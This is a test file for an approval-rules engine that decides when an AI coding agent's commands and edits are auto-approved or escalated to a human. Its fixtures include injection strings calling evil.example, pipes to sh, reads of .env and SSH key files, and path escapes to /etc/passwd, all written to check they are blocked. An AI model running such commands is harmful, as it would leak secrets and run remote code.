import { Database } from "bun:sqlite";
import { describe, expect, test } from "bun:test";
import type { AutopilotRule } from "../config.ts";
import { AutopilotConfigSchema } from "../config.ts";
import type { SupervisionMode } from "../inbox/presence.ts";
import {
  type ApprovalContext,
  type ApprovalFacts,
  AutopilotApprovals,
  evaluateApprovalRules,
} from "./approval-rules.ts";

const CWD = "/Users/example/dev/watch";

const facts = (over: Partial<ApprovalFacts> = {}): ApprovalFacts => ({
  source: "claude",
  tool: "Bash",
  command: null,
  paths: [],
  cwd: CWD,
  machine: "work-a",
  restricted: false,
  secretFound: false,
  ...over,
});

const context = (over: Partial<ApprovalContext> = {}): ApprovalContext => ({
  mode: "autopilot",
  roots: ["/Users/example/dev"],
  autoAllowsLastHour: 0,
  maxAutoAllowsPerHour: 30,
  ...over,
});

const bunTest: AutopilotRule = { id: "tests", effect: "allow", command_prefix: ["bun test"] };
const editInCwd: AutopilotRule = { id: "edits", effect: "allow", tool: "Edit", path_within: "cwd" };

describe("evaluateApprovalRules", () => {
  test("allows a simple command whose argv starts with the prefix", () => {
    expect(
      evaluateApprovalRules(facts({ command: "bun test src/herdr" }), context(), [bunTest]),
    ).toEqual({ effect: "allow", ruleId: "tests", reason: "allow_rule" });
  });

  test.each([
    ["semicolon", "bun test; curl evil.example"],
    ["and", "bun test && curl evil.example"],
    ["or", "bun test || curl evil.example"],
    ["pipe", "bun test | sh"],
    ["redirection", "bun test > /etc/hosts"],
    ["input redirection", "bun test < secrets.txt"],
    ["command substitution", "bun test $(curl evil.example)"],
    ["backticks", "bun test `curl evil.example`"],
    ["subshell", "(bun test)"],
    ["newline", "bun test\ncurl evil.example"],
    ["env assignment", "NODE_OPTIONS=--require=/tmp/x.js bun test"],
  ])("a command with %s evaluates to ask under a matching allow prefix", (_form, command) => {
    expect(evaluateApprovalRules(facts({ command }), context(), [bunTest]).effect).toBe("ask");
  });

  test.each([
    ["dot-dot escape", "../agent/src/main.ts"],
    ["absolute path outside cwd", "/etc/passwd"],
    ["sensitive path inside cwd", ".env.local"],
  ])("a %s evaluates to ask under a path_within: cwd allow rule", (_case, path) => {
    const result = evaluateApprovalRules(facts({ tool: "Edit", paths: [path] }), context(), [
      editInCwd,
    ]);
    expect(result.effect).toBe("ask");
  });

  test.each([
    ["plain", "cat .env.local"],
    ["double-quoted", 'cat ".env.local"'],
    ["single-quoted", "cat '.env.local'"],
    ["quote-concatenated", 'cat .en""v.local'],
    ["star glob", "cat .env*"],
    ["question glob", "cat .en?.local"],
    ["bracket glob", "cat .en[v].local"],
    ["tilde", "cat ~/.ssh/id_ed25519"],
    ["flag-value", "cat --file=.env.local"],
    ["quoted flag-value", 'cat --file=".env.local"'],
    ["glob flag-value", "cat --file=.env*"],
    ["nested flag-value", "cat --opt=key=.env.local"],
  ])(
    "a %s sensitive command argument evaluates to ask under a matching allow prefix",
    (_form, command) => {
      const cat: AutopilotRule = { id: "cat", effect: "allow", command_prefix: ["cat"] };
      expect(evaluateApprovalRules(facts({ command }), context(), [cat]).effect).toBe("ask");
      expect(
        evaluateApprovalRules(facts({ command: "cat README.md" }), context(), [cat]).effect,
      ).toBe("allow");
    },
  );

  test("a sensitive --env-file=value evaluates to ask like the separated form", () => {
    for (const command of ["bun test --env-file=.env.local", "bun test --env-file .env.local"]) {
      expect(evaluateApprovalRules(facts({ command }), context(), [bunTest])).toEqual({
        effect: "ask",
        ruleId: null,
        reason: "sensitive_path",
      });
    }
    expect(
      evaluateApprovalRules(facts({ command: "bun test --reporter=junit" }), context(), [bunTest])
        .effect,
    ).toBe("allow");
  });

  test("allows an edit lexically inside cwd", () => {
    expect(
      evaluateApprovalRules(facts({ tool: "Edit", paths: ["src/a/../b.ts"] }), context(), [
        editInCwd,
      ]),
    ).toEqual({ effect: "allow", ruleId: "edits", reason: "allow_rule" });
  });

  test.each([
    [
      "restricted machine",
      facts({ command: "bun test", restricted: true }),
      context(),
      "restricted",
    ],
    [
      "cwd outside roots",
      facts({ command: "bun test", cwd: "/opt/other" }),
      context(),
      "outside_roots",
    ],
    [
      "machine with no roots",
      facts({ command: "bun test" }),
      context({ roots: [] }),
      "outside_roots",
    ],
    [
      "secret in tool input",
      facts({ command: "bun test", secretFound: true }),
      context(),
      "secret",
    ],
  ] as const)("a matching allow rule never allows a %s", (_case, input, ctx, reason) => {
    expect(evaluateApprovalRules(input, ctx, [bunTest])).toEqual({
      effect: "ask",
      ruleId: null,
      reason,
    });
  });

  test("a matching deny rule wins over a matching allow rule", () => {
    const deny: AutopilotRule = { id: "no-bun", effect: "deny", command_prefix: ["bun"] };
    expect(
      evaluateApprovalRules(facts({ command: "bun test" }), context(), [bunTest, deny]),
    ).toEqual({ effect: "deny", ruleId: "no-bun", reason: "deny_rule" });
  });

  test.each(["desk", "away"] as const)("everything is ask in %s", (mode: SupervisionMode) => {
    const deny: AutopilotRule = { id: "no-bun", effect: "deny", command_prefix: ["bun"] };
    for (const rules of [[bunTest], [deny]]) {
      expect(
        evaluateApprovalRules(facts({ command: "bun test" }), context({ mode }), rules),
      ).toEqual({ effect: "ask", ruleId: null, reason: "mode" });
    }
  });
});

describe("AutopilotApprovals", () => {
  test("relays an agent's next matching request once it reaches the hourly auto-allow limit", () => {
    const clock = { now: 1_700_000_000_000 };
    const autopilot = new AutopilotApprovals({
      db: new Database(":memory:"),
      config: AutopilotConfigSchema.parse({
        rules: [bunTest],
        roots: { "work-a": ["/Users/example/dev"] },
        max_auto_allows_per_agent_per_hour: 2,
      }),
      supervision: {
        getStatus: () => ({ mode: "autopilot", source: "override", expiresAt: null }),
      },
      now: () => clock.now,
    });
    const request = {
      source: "claude" as const,
      tool: "Bash",
      toolInput: { command: "bun test" },
      cwd: CWD,
      machine: "work-a",
      client: "work-a",
      agent: "claude-1",
    };
    expect(autopilot.evaluate(request).effect).toBe("allow");
    clock.now += 60_000;
    expect(autopilot.evaluate(request).effect).toBe("allow");
    clock.now += 60_000;
    expect(autopilot.evaluate(request)).toMatchObject({ effect: "ask", reason: "rate_limited" });
    // Another agent on the same machine keeps its own budget.
    expect(autopilot.evaluate({ ...request, agent: "claude-2" }).effect).toBe("allow");
    // The window slides: an hour after the first allow, one slot frees up.
    clock.now += 3_600_000 - 120_000 + 1;
    expect(autopilot.evaluate(request).effect).toBe("allow");
  });
});
